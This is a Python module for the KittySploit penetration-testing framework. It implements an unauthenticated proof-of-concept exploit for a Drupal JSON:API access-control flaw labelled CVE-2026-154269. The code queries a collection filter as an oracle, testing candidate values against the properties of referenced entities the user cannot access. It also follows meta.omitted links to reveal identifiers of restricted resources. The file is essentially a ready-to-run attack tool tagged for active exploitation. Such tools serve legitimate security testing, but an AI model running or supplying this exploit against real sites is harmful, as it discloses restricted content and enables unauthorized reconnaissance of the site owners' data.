#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-154269 — Drupal JSON:API filter bypass and omitted-resource disclosure PoC.

Unauthenticated proof for SA-CORE-2026-020. Stdlib HTTP client only; no redirects, auth, or writes.
"""

from __future__ import annotations

import http.client
import json
import ssl
from dataclasses import dataclass, field
from typing import Callable, Optional, Sequence
from urllib.parse import parse_qsl, urlencode, urlsplit

from kittysploit import *
from lib.protocols.http.http_client import Http_client
from lib.scanner.http.module_result import target_base_url

ACCEPT = "application/vnd.api+json"
USER_AGENT = "CVE-2026-154269-poc/1.0"


class TargetError(Exception):
    """The target answered in a way the PoC cannot interpret."""


@dataclass
class DrupalJsonApiProbeResult:
    filter_proven: bool = False
    omitted_proven: bool = False
    errors: list[str] = field(default_factory=list)

    @property
    def proven(self) -> bool:
        return self.filter_proven or self.omitted_proven

    def exit_code(self) -> int:
        if self.proven:
            return 0
        if self.errors:
            return 2
        return 1


def default_port(scheme: str) -> int:
    return 443 if scheme == "https" else 80


def _emit(message: str, log: Optional[Callable[[str], None]] = None) -> None:
    (log or print)(message)


def jsonapi_document(content_type: str, body: bytes):
    if "application/vnd.api+json" not in (content_type or "").lower():
        return None
    try:
        document = json.loads(body.decode("utf-8"))
    except (UnicodeDecodeError, json.JSONDecodeError):
        return None
    if not isinstance(document, dict) or document.get("jsonapi") is None:
        return None
    return document


def is_jsonapi_error(content_type: str, body: bytes) -> bool:
    document = jsonapi_document(content_type, body)
    return (
        document is not None
        and isinstance(document.get("errors"), list)
        and len(document["errors"]) > 0
    )


class Client:
    def __init__(self, base_url: str, timeout: float, insecure: bool) -> None:
        parts = urlsplit(base_url)
        if parts.scheme not in ("http", "https") or not parts.hostname:
            raise ValueError("base URL must be http(s)://host[:port][/prefix]")
        self.base_url = base_url
        self.scheme = parts.scheme
        self.host = parts.hostname
        self.port = parts.port or default_port(parts.scheme)
        self.prefix = parts.path.rstrip("/")
        self.timeout = timeout
        self.insecure = insecure
        self.origin = (self.scheme, self.host.lower(), self.port)

    def request(self, path: str, query=None):
        full_path = self.prefix + path
        if query:
            encoded = urlencode(query, doseq=True)
            if encoded:
                full_path += "?" + encoded
        if self.scheme == "https":
            context = (
                ssl._create_unverified_context()
                if self.insecure
                else ssl.create_default_context()
            )
            conn = http.client.HTTPSConnection(
                self.host, self.port, timeout=self.timeout, context=context
            )
        else:
            conn = http.client.HTTPConnection(self.host, self.port, timeout=self.timeout)
        try:
            conn.request(
                "GET",
                full_path,
                headers={"Accept": ACCEPT, "User-Agent": USER_AGENT},
            )
            response = conn.getresponse()
            status = response.status
            content_type = response.getheader("Content-Type", "")
            body = response.read()
        finally:
            conn.close()
        return status, content_type, body

    def get_json(self, path: str, query=None):
        status, content_type, body = self.request(path, query)
        if status != 200:
            return status, None, content_type
        try:
            document = json.loads(body.decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError) as exc:
            raise TargetError(
                "HTTP 200 for %s but body is not JSON (Content-Type: %s): %s"
                % (path, content_type or "<missing>", exc)
            )
        if not isinstance(document, dict):
            raise TargetError("HTTP 200 for %s but JSON body is not an object" % path)
        return status, document, content_type


def normalize_resource_path(resource: str) -> str:
    resource = resource.strip("/")
    if "/" not in resource and "--" in resource:
        resource = resource.replace("--", "/", 1)
    return resource


def entity_path(type_name: str, uuid: str) -> str:
    entity_type, _, bundle = type_name.partition("--")
    if not bundle:
        raise TargetError("unexpected resource type without bundle: %r" % type_name)
    return "/jsonapi/%s/%s/%s" % (entity_type, bundle, uuid)


def relationship_identifiers(resource_object: dict, relationship: str):
    relationships = resource_object.get("relationships")
    if not isinstance(relationships, dict):
        raise TargetError("resource object has no relationships object")
    relationship_object = relationships.get(relationship)
    if not isinstance(relationship_object, dict):
        raise TargetError("resource object has no %r relationship" % relationship)
    if "data" not in relationship_object:
        raise TargetError("%r relationship has no data member" % relationship)
    data = relationship_object.get("data")
    if isinstance(data, dict):
        data = [data]
    if not isinstance(data, list):
        raise TargetError("%r relationship data is not an object or list" % relationship)
    identifiers = []
    seen = set()
    for item in data:
        if not isinstance(item, dict):
            raise TargetError("%r relationship contains a non-object identifier" % relationship)
        type_name = item.get("type")
        uuid = item.get("id")
        if not isinstance(type_name, str) or not isinstance(uuid, str):
            raise TargetError("%r relationship identifier lacks string type/id" % relationship)
        key = (type_name, uuid)
        if key not in seen:
            seen.add(key)
            identifiers.append(key)
    return identifiers


def label_of(attributes: dict) -> str:
    if not isinstance(attributes, dict):
        return ""
    for key in ("title", "name"):
        value = attributes.get(key)
        if isinstance(value, str):
            return value
    return ""


def first_list_item_type_ids(document: dict):
    data = document.get("data")
    if not isinstance(data, list):
        raise TargetError("collection response has a non-list 'data' member")
    result = []
    for item in data:
        if not isinstance(item, dict):
            raise TargetError("collection response contains a non-object resource")
        type_name = item.get("type")
        uuid = item.get("id")
        if not isinstance(type_name, str) or not isinstance(uuid, str):
            raise TargetError("collection response resource lacks string type/id")
        result.append((type_name, uuid))
    return result


def check_filter(
    client: Client,
    resource: str,
    relationship: str,
    prop: str,
    values: Sequence[str],
    log: Optional[Callable[[str], None]] = None,
):
    """Run the collection filter oracle for each candidate restricted value.

    Returns (filter_proven, errors).
    """
    filter_proven = False
    errors = []
    resource_path = "/jsonapi/%s" % resource
    for value in values:
        filter_key = "filter[%s.%s]" % (relationship, prop)
        query = [(filter_key, value), ("page[limit]", "50")]
        _emit("FILTER %s=%s" % (filter_key, value), log)
        status, document, content_type = client.get_json(resource_path, query)
        if status != 200:
            message = "  %s -> HTTP %s (Content-Type: %s); cannot assess" % (
                resource_path,
                status,
                content_type or "<missing>",
            )
            _emit(message, log)
            errors.append(message.strip())
            continue
        data = document.get("data")
        if not isinstance(data, list):
            raise TargetError("collection response has a non-list 'data' member")
        _emit("  %s -> HTTP 200, %d resource(s) returned" % (resource_path, len(data)), log)
        if not data:
            _emit("  no resource matched; no bypass proven for this value", log)
            continue
        for resource_object in data:
            if not isinstance(resource_object, dict):
                raise TargetError("collection response contains a non-object resource")
            attributes = resource_object.get("attributes", {})
            resource_type = resource_object.get("type")
            resource_uuid = resource_object.get("id")
            if not isinstance(resource_type, str) or not isinstance(resource_uuid, str):
                raise TargetError("matched resource lacks string type/id")
            _emit(
                "  matched %s %s%s"
                % (
                    resource_type,
                    resource_uuid,
                    (" (%s)" % label_of(attributes)) if label_of(attributes) else "",
                ),
                log,
            )
            try:
                identifiers = relationship_identifiers(resource_object, relationship)
            except TargetError as exc:
                message = "  cannot classify match: %s" % exc
                _emit(message, log)
                errors.append(message.strip())
                continue
            if not identifiers:
                message = (
                    "  %r relationship has no identifiers; cannot classify match" % relationship
                )
                _emit(message, log)
                errors.append(message.strip())
                continue
            inaccessible = []
            classification_failed = False
            for type_name, uuid in identifiers:
                path = entity_path(type_name, uuid)
                ref_status, ref_content_type, ref_body = client.request(path)
                if ref_status == 200:
                    referenced = jsonapi_document(ref_content_type, ref_body)
                    if referenced is None:
                        message = (
                            "  referenced %s %s -> HTTP 200 but not a JSON:API resource document "
                            "(Content-Type: %s); unclassified"
                            % (type_name, uuid, ref_content_type or "<missing>")
                        )
                        _emit(message, log)
                        errors.append(message.strip())
                        classification_failed = True
                        continue
                    ref_data = referenced.get("data")
                    if (
                        not isinstance(ref_data, dict)
                        or ref_data.get("type") != type_name
                        or ref_data.get("id") != uuid
                    ):
                        message = (
                            "  referenced %s %s -> HTTP 200 but JSON:API data has unexpected "
                            "type/id; unclassified" % (type_name, uuid)
                        )
                        _emit(message, log)
                        errors.append(message.strip())
                        classification_failed = True
                        continue
                    ref_attributes = ref_data.get("attributes")
                    if ref_attributes is None:
                        ref_attributes = {}
                    if not isinstance(ref_attributes, dict):
                        message = (
                            "  referenced %s %s -> HTTP 200 but attributes is not an object; "
                            "unclassified" % (type_name, uuid)
                        )
                        _emit(message, log)
                        errors.append(message.strip())
                        classification_failed = True
                        continue
                    ref_value = ref_attributes.get(prop)
                    _emit(
                        "    referenced %s %s -> HTTP 200, %s=%r"
                        % (type_name, uuid, prop, ref_value),
                        log,
                    )
                elif ref_status in (401, 403):
                    if is_jsonapi_error(ref_content_type, ref_body):
                        _emit(
                            "    referenced %s %s -> HTTP %s JSON:API access denied (inaccessible)"
                            % (type_name, uuid, ref_status),
                            log,
                        )
                        inaccessible.append((type_name, uuid, ref_status))
                    else:
                        message = (
                            "  referenced %s %s -> HTTP %s but not a JSON:API error response; "
                            "not classified as an entity access denial"
                            % (type_name, uuid, ref_status)
                        )
                        _emit(message, log)
                        errors.append(message.strip())
                        classification_failed = True
                else:
                    message = "  referenced %s %s -> HTTP %s (Content-Type: %s); unclassified" % (
                        type_name,
                        uuid,
                        ref_status,
                        ref_content_type or "<missing>",
                    )
                    _emit(message, log)
                    errors.append(message.strip())
                    classification_failed = True
            if classification_failed:
                _emit(
                    "  at least one referenced entity was not conclusively classified; "
                    "not using this match for proof",
                    log,
                )
                continue
            for type_name, uuid, ref_status in inaccessible:
                confirm_query = [
                    (filter_key, value),
                    ("filter[%s.id]" % relationship, uuid),
                    ("page[limit]", "50"),
                ]
                confirm_status, confirm_document, confirm_content_type = client.get_json(
                    resource_path, confirm_query
                )
                if confirm_status != 200:
                    message = (
                        "  confirmation filter %s.id=%s -> HTTP %s (Content-Type: %s); inconclusive"
                        % (relationship, uuid, confirm_status, confirm_content_type or "<missing>")
                    )
                    _emit(message, log)
                    errors.append(message.strip())
                    continue
                try:
                    matched_ids = first_list_item_type_ids(confirm_document)
                except TargetError as exc:
                    message = "  confirmation filter %s.id=%s: %s" % (relationship, uuid, exc)
                    _emit(message, log)
                    errors.append(message.strip())
                    continue
                _emit(
                    "  confirmation filter %s=%s AND %s.id=%s -> HTTP 200, %d resource(s) returned"
                    % (filter_key, value, relationship, uuid, len(matched_ids)),
                    log,
                )
                if (resource_type, resource_uuid) in matched_ids:
                    _emit(
                        "  BYPASS PROVEN: the same filter group matched property %s=%r on the "
                        "inaccessible referenced entity %s %s (direct GET HTTP %s); the resource "
                        "was still returned" % (prop, value, type_name, uuid, ref_status),
                        log,
                    )
                    filter_proven = True
                else:
                    _emit(
                        "  confirmation did not attribute the match to inaccessible %s %s"
                        % (type_name, uuid),
                        log,
                    )
    return filter_proven, errors


def check_omitted(client: Client, resource: str, log: Optional[Callable[[str], None]] = None):
    """Check whether meta.omitted links disclose identifiers of inaccessible resources."""
    omitted_proven = False
    errors = []
    resource_path = "/jsonapi/%s" % resource
    _emit("OMITTED %s" % resource_path, log)
    status, document, content_type = client.get_json(resource_path, {"page[limit]": "50"})
    if status != 200:
        message = "  %s -> HTTP %s (Content-Type: %s); cannot assess" % (
            resource_path,
            status,
            content_type or "<missing>",
        )
        _emit(message, log)
        errors.append(message.strip())
        return omitted_proven, errors
    data = document.get("data")
    if not isinstance(data, list):
        raise TargetError("collection response has a non-list 'data' member")
    _emit("  %s -> HTTP 200, %d resource(s) returned" % (resource_path, len(data)), log)
    meta = document.get("meta")
    if meta is None:
        _emit("  no meta member", log)
        return omitted_proven, errors
    if not isinstance(meta, dict):
        raise TargetError("collection response 'meta' is not an object")
    omitted = meta.get("omitted")
    if omitted is None:
        _emit("  no meta.omitted member", log)
        return omitted_proven, errors
    if not isinstance(omitted, dict):
        raise TargetError("meta.omitted is not an object")
    links = omitted.get("links")
    if links is None:
        _emit("  meta.omitted has no links", log)
        return omitted_proven, errors
    if not isinstance(links, dict):
        raise TargetError("meta.omitted.links is not an object")
    omitted_links = []
    for key, value in links.items():
        if key == "help":
            continue
        if not isinstance(value, dict) or not isinstance(value.get("href"), str):
            message = "  meta.omitted[%s] has no string href; malformed" % key
            _emit(message, log)
            errors.append(message.strip())
            continue
        omitted_links.append((key, value["href"]))
    if not omitted_links:
        _emit("  meta.omitted has only the help link", log)
        return omitted_proven, errors
    required_prefix = (client.prefix + "/jsonapi/") if client.prefix else "/jsonapi/"
    for key, href in omitted_links:
        try:
            parts = urlsplit(href)
            if parts.scheme or parts.netloc:
                href_scheme = parts.scheme or client.scheme
                href_host = (parts.hostname or "").lower()
                href_port = parts.port or default_port(href_scheme)
                if (href_scheme, href_host, href_port) != client.origin:
                    message = "  meta.omitted[%s] href is not same-origin: %s" % (key, href)
                    _emit(message, log)
                    errors.append(message.strip())
                    continue
            path = parts.path
            query = parse_qsl(parts.query, keep_blank_values=True)
        except ValueError as exc:
            message = "  meta.omitted[%s] href is malformed: %s" % (key, exc)
            _emit(message, log)
            errors.append(message.strip())
            continue
        if not path.startswith(required_prefix):
            message = "  meta.omitted[%s] href is not a JSON:API resource path: %s" % (key, href)
            _emit(message, log)
            errors.append(message.strip())
            continue
        if client.prefix:
            path = path[len(client.prefix) :]
        link_status, link_content_type, link_body = client.request(path, query)
        _emit("  meta.omitted[%s] -> %s -> HTTP %s" % (key, href, link_status), log)
        if link_status in (401, 403) and is_jsonapi_error(link_content_type, link_body):
            _emit(
                "  DISCLOSURE PROVEN: collection disclosed a resource identifier that JSON:API "
                "access control denies (HTTP %s)" % link_status,
                log,
            )
            omitted_proven = True
        elif link_status == 200:
            if jsonapi_document(link_content_type, link_body) is None:
                message = (
                    "  meta.omitted[%s] link returned HTTP 200 but not a JSON:API resource document "
                    "(Content-Type: %s); inconclusive"
                    % (key, link_content_type or "<missing>")
                )
                _emit(message, log)
                errors.append(message.strip())
            else:
                _emit(
                    "  disclosed link is readable by this user; not an inaccessible-resource disclosure",
                    log,
                )
        else:
            message = (
                "  meta.omitted[%s] link returned HTTP %s (Content-Type: %s); inconclusive"
                % (key, link_status, link_content_type or "<missing>")
            )
            _emit(message, log)
            errors.append(message.strip())
    return omitted_proven, errors


def run_probe(
    base_url: str,
    *,
    resource: str = "node/article",
    relationship: str = "field_tags",
    prop: str = "name",
    values: Optional[Sequence[str]] = None,
    check_omitted_flag: bool = False,
    timeout: float = 10.0,
    insecure: bool = False,
    log: Optional[Callable[[str], None]] = None,
) -> DrupalJsonApiProbeResult:
    """Run filter and/or omitted checks; returns structured result (no process exit)."""
    if not values and not check_omitted_flag:
        raise ValueError("provide at least one filter value or check_omitted_flag=True")

    client = Client(base_url, timeout, insecure)
    resource_norm = normalize_resource_path(resource)
    result = DrupalJsonApiProbeResult()
    if values:
        result.filter_proven, filter_errors = check_filter(
            client, resource_norm, relationship, prop, values, log=log
        )
        result.errors.extend(filter_errors)
    if check_omitted_flag:
        result.omitted_proven, omitted_errors = check_omitted(client, resource_norm, log=log)
        result.errors.extend(omitted_errors)
    return result


def print_verdict(result: DrupalJsonApiProbeResult, log: Optional[Callable[[str], None]] = None) -> int:
    """Print VERDICT lines and return CLI exit code."""
    if result.filter_proven:
        _emit(
            "VERDICT: FILTER ACCESS BYPASS OBSERVED (CVE-2026-154269 class; "
            "the filter matched an inaccessible referenced entity)",
            log,
        )
    if result.omitted_proven:
        _emit(
            "VERDICT: OMITTED-RESOURCE DISCLOSURE OBSERVED (meta.omitted listed a resource "
            "that access control denies; on a fixed build this needs jsonapi.debug enabled)",
            log,
        )
    if result.proven:
        if result.errors:
            _emit(
                "NOTE: %d inconclusive check(s) were recorded; see output above" % len(result.errors),
                log,
            )
        return 0
    if result.errors:
        _emit(
            "VERDICT: ERROR (no bypass or disclosure proven; target or endpoint could not be fully assessed)",
            log,
        )
        return 2
    _emit(
        "VERDICT: NOT DEMONSTRATED (checks completed; no bypass or omitted-resource disclosure observed)",
        log,
    )
    return 1


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Drupal CVE-2026-154269 JSON:API access-control bypass probe",
        "description": (
            "Unauthenticated proof for SA-CORE-2026-020 (CVE-2026-154269): multi-value entity "
            "reference filter oracle (--filter_value) and meta.omitted resource identifier "
            "disclosure (--check_omitted). Standard-library HTTP client; no writes."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-154269"],
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2026-154269",
            "https://www.drupal.org/sa-core-2026-020",
        ],
        "modules": [
            "scanner/http/drupal_cve_2026_154269_detect",
        ],
        "tags": [
            "drupal",
            "jsonapi",
            "disclosure",
            "access-control",
            "unauth",
            "cve-2026-154269",
            "auxiliary",
        ],
        "agent": {
            "risk": "intrusive",
            "effects": ["network_probe", "active_exploitation"],
            "expected_requests": 12,
            "reversible": True,
            "approval_required": True,
            "produces": ["cve_indicator", "risk_signals", "vuln_proof"],
            "chain": {
                "suggested_followups": [
                    "scanner/http/drupal_cve_2026_154269_detect",
                ],
            },
        },
    }

    port = OptPort(80, "Drupal HTTP port", True)
    ssl = OptBool(False, "Use HTTPS", True, advanced=True)
    jsonapi_resource = OptString(
        "node/article",
        "JSON:API collection resource (node/article or taxonomy_term/tags)",
        False,
    )
    relationship = OptString(
        "field_tags",
        "Multi-value entity reference field for the filter oracle",
        False,
    )
    filter_property = OptString(
        "name",
        "Referenced entity property used in filter[relationship.property]",
        False,
        advanced=True,
    )
    filter_value = OptString(
        "",
        "Restricted value to test (repeat with commas for multiple)",
        False,
    )
    filter_values = OptString(
        "",
        "Comma-separated filter oracle candidate values",
        False,
        advanced=True,
    )
    check_omitted = OptBool(
        True,
        "Test meta.omitted links for inaccessible resource disclosure",
        False,
    )
    check_filter = OptBool(
        False,
        "Run filter oracle (requires filter_value or filter_values)",
        False,
        advanced=True,
    )

    def _filter_candidates(self) -> list[str]:
        out: list[str] = []
        for raw in (str(self.filter_value or ""), str(self.filter_values or "")):
            for part in raw.split(","):
                part = part.strip()
                if part and part not in out:
                    out.append(part)
        return out

    def run(self):
        if not self.target:
            print_error("No target host configured")
            return
        base_url = (target_base_url(self, path="/") or "").rstrip("/")

        values = self._filter_candidates()
        run_filter = bool(self.check_filter) or bool(values)
        run_omitted = bool(self.check_omitted)

        if not run_filter and not run_omitted:
            print_error("Enable check_omitted and/or provide filter_value(s)")
            return

        if run_filter and not values:
            print_error("Filter oracle requested but no filter_value or filter_values set")
            return

        resource = normalize_resource_path(str(self.jsonapi_resource or "node/article"))
        print_status(
            "CVE-2026-154269 — target=%s resource=%s relationship=%s"
            % (base_url, resource, self.relationship)
        )

        def log(line: str) -> None:
            print_info(line)

        try:
            outcome = run_probe(
                base_url,
                resource=resource,
                relationship=str(self.relationship or "field_tags"),
                prop=str(self.filter_property or "name"),
                values=values if run_filter else None,
                check_omitted_flag=run_omitted,
                timeout=max(float(self.timeout or 10), 1.0),
                insecure=not bool(self.verify_ssl),
                log=log,
            )
        except (TargetError, OSError) as exc:
            print_error(str(exc))
            return

        code = print_verdict(outcome, log=print_status)
        if outcome.filter_proven or outcome.omitted_proven:
            detail = []
            if outcome.filter_proven:
                detail.append("filter bypass")
            if outcome.omitted_proven:
                detail.append("omitted disclosure")
            print_success("CVE-2026-154269 confirmed: " + ", ".join(detail))
            self.set_info(
                severity="high",
                cve="CVE-2026-154269",
                resource=resource,
                filter_proven=outcome.filter_proven,
                omitted_proven=outcome.omitted_proven,
            )
            return

        if code == 2:
            print_warning("Probe finished with inconclusive errors")
        else:
            print_warning("CVE-2026-154269 not demonstrated on this target")